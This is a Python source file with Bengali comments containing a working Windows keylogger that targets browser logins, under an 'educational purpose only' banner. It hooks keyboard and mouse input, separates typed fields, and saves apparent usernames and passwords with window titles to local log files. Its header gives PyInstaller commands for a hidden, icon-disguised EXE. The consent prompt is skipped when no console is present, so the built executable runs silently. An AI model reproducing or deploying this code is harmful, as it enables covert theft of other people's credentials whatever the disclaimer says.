"""
⚠️ EDUCATIONAL PURPOSE ONLY ⚠️
শুধুমাত্র নিজের PC তে testing এর জন্য
অন্যের PC তে ব্যবহার করা অবৈধ এবং শাস্তিযোগ্য অপরাধ
# Basic EXE
pyinstaller --onefile simple_keylogger.py

# Console window ছাড়া (background এ চলবে)
pyinstaller --onefile --noconsole simple_keylogger.py

# Custom icon সহ
pyinstaller --onefile --noconsole --icon=myicon.ico simple_keylogger.py

# অথবা EXE বানান
python -m PyInstaller --onefile --hidden-import=pynput.keyboard --hidden-import=pynput.mouse simple_keylogger.py


python -m PyInstaller --onefile --icon=myicon.ico --hidden-import=pynput.keyboard --hidden-import=pynput.mouse simple_keylogger.py
"""
"""
⚠️ EDUCATIONAL PURPOSE ONLY ⚠️
শুধুমাত্র নিজের PC তে testing এর জন্য
"""

from pynput import keyboard, mouse
from datetime import datetime
import os
import win32gui
import win32process
import psutil
import threading

# Log file
LOG_FILE = "login_credentials.txt"

class ImprovedLoginKeylogger:
    def __init__(self, log_file):
        self.log_file = log_file
        self.current_text = ""
        self.saved_fields = []  # সব field এর data রাখবে
        self.current_window = ""
        self.last_click_time = None
        self.session_data = {
            'fields': [],
            'url': '',
            'timestamp': ''
        }
        self.realtime_log = "realtime_keys.txt"  # Real-time keystroke log
        
    def get_active_window_info(self):
        """বর্তমান active window এর info"""
        try:
            hwnd = win32gui.GetForegroundWindow()
            window_title = win32gui.GetWindowText(hwnd)
            
            _, pid = win32process.GetWindowThreadProcessId(hwnd)
            process = psutil.Process(pid)
            process_name = process.name().lower()
            
            browsers = ['chrome.exe', 'firefox.exe', 'msedge.exe', 'brave.exe', 
                       'opera.exe', 'iexplore.exe']
            is_browser = any(browser in process_name for browser in browsers)
            
            return window_title, is_browser
        except:
            return "", False
    
    def write_realtime(self):
        """প্রতিটা keystroke instant save করো"""
        window_title, is_browser = self.get_active_window_info()
        if is_browser:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            with open(self.realtime_log, 'a', encoding='utf-8') as f:
                f.write(f"[{timestamp}] {window_title[:40]} | {self.current_text}\n")
                f.flush()  # Instantly write to disk
    
    def save_current_field(self):
        """বর্তমান field এর data save করো"""
        if len(self.current_text.strip()) > 0:
            self.saved_fields.append(self.current_text)
            print(f"[✓] Field saved: {self.current_text[:20]}...")  # DEBUG
            self.current_text = ""
    
    def save_login_session(self):
        """পুরো login session একসাথে save করো"""
        if len(self.saved_fields) >= 2:  # কমপক্ষে 2টা field (username + password)
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            window_title, _ = self.get_active_window_info()
            
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(f"\n{'='*60}\n")
                f.write(f"⏰ Time: {timestamp}\n")
                f.write(f"🌐 Website: {window_title}\n")
                
                # প্রথমটা সাধারণত username, পরেরটা password
                if len(self.saved_fields) >= 1:
                    f.write(f"👤 Field 1 (Username): {self.saved_fields[0]}\n")
                if len(self.saved_fields) >= 2:
                    f.write(f"🔑 Field 2 (Password): {self.saved_fields[1]}\n")
                
                # যদি আরও field থাকে
                for i, field in enumerate(self.saved_fields[2:], start=3):
                    f.write(f"📝 Field {i}: {field}\n")
                
                f.write(f"{'='*60}\n")
                f.flush()
            
            print(f"[✓✓] Login session saved! ({len(self.saved_fields)} fields)")
            self.saved_fields = []
    
    def on_press(self, key):
        try:
            window_title, is_browser = self.get_active_window_info()
            
            # Window change check
            if window_title != self.current_window:
                # পুরনো window এর data save করো
                if self.current_text:
                    self.save_current_field()
                if self.saved_fields:
                    self.save_login_session()
                
                self.current_window = window_title
                self.current_text = ""
                self.saved_fields = []
            
            # শুধু browser এ কাজ করবে
            if not is_browser:
                return
            
            try:
                # Normal character
                if hasattr(key, 'char') and key.char is not None:
                    self.current_text += key.char
                    # Real-time save করো file এ
                    self.write_realtime()
                    
            except AttributeError:
                # Special keys
                if key == keyboard.Key.tab:
                    # TAB = next field
                    self.save_current_field()
                    
                elif key == keyboard.Key.enter:
                    # ENTER = form submit
                    if self.current_text:
                        self.save_current_field()
                    self.save_login_session()
                    
                elif key == keyboard.Key.space:
                    self.current_text += ' '
                    
                elif key == keyboard.Key.backspace:
                    if len(self.current_text) > 0:
                        self.current_text = self.current_text[:-1]
                        
        except Exception as e:
            print(f"[Error]: {e}")
    
    def on_click(self, x, y, button, pressed):
        """Mouse click detect করো - field change এর জন্য"""
        if pressed:  # শুধু click down
            try:
                _, is_browser = self.get_active_window_info()
                if is_browser and self.current_text:
                    # Mouse click = field change
                    self.save_current_field()
            except:
                pass
    
    def on_release(self, key):
        # ESC = stop
        if key == keyboard.Key.esc:
            # শেষ data save করো
            if self.current_text:
                self.save_current_field()
            if self.saved_fields:
                self.save_login_session()
            
            print("\n[!] Keylogger stopped (ESC pressed)")
            with open(self.log_file, 'a', encoding='utf-8') as f:
                f.write(f"\n[Session Ended: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}]\n\n")
            return False
    
    def start(self):
        print("="*60)
        print("🔐 Improved Login Keylogger Started")
        print("="*60)
        print(f"📝 File: {os.path.abspath(self.log_file)}")
        print(f"⏰ Started: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print("\n✅ Features:")
        print("   ✓ Browser only")
        print("   ✓ Mouse click detection")
        print("   ✓ TAB key detection")
        print("   ✓ Auto field separation")
        print("   ✓ ENTER = save session")
        print("\n⚠️  Press ESC to stop")
        print("="*60 + "\n")
        
        # Header
        with open(self.log_file, 'a', encoding='utf-8') as f:
            f.write(f"\n\n{'#'*60}\n")
            f.write(f"LOGIN CREDENTIALS LOG\n")
            f.write(f"Started: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"{'#'*60}\n")
        
        # Start keyboard listener
        keyboard_listener = keyboard.Listener(
            on_press=self.on_press,
            on_release=self.on_release)
        
        # Start mouse listener
        mouse_listener = mouse.Listener(on_click=self.on_click)
        
        keyboard_listener.start()
        mouse_listener.start()
        
        keyboard_listener.join()
        mouse_listener.stop()

if __name__ == "__main__":
    import sys
    
    if hasattr(sys, 'stdin') and sys.stdin:
        print("\n" + "!"*60)
        print("⚠️  WARNING: EDUCATIONAL PURPOSE ONLY")
        print("!"*60)
        print("এই tool শুধুমাত্র:")
        print("✅ নিজের PC তে testing এর জন্য")
        print("✅ Cybersecurity শেখার জন্য")
        print("\n❌ অন্যের PC তে ব্যবহার করা ILLEGAL")
        print("!"*60 + "\n")
        
        response = input("আপনি কি নিজের PC তে test করতে চান? (yes/no): ")
        
        if response.lower() in ['yes', 'y', 'হ্যাঁ', 'ha']:
            keylogger = ImprovedLoginKeylogger(LOG_FILE)
            keylogger.start()
        else:
            print("\n[!] Keylogger শুরু হয়নি।")
    else:
        keylogger = ImprovedLoginKeylogger(LOG_FILE)
        keylogger.start()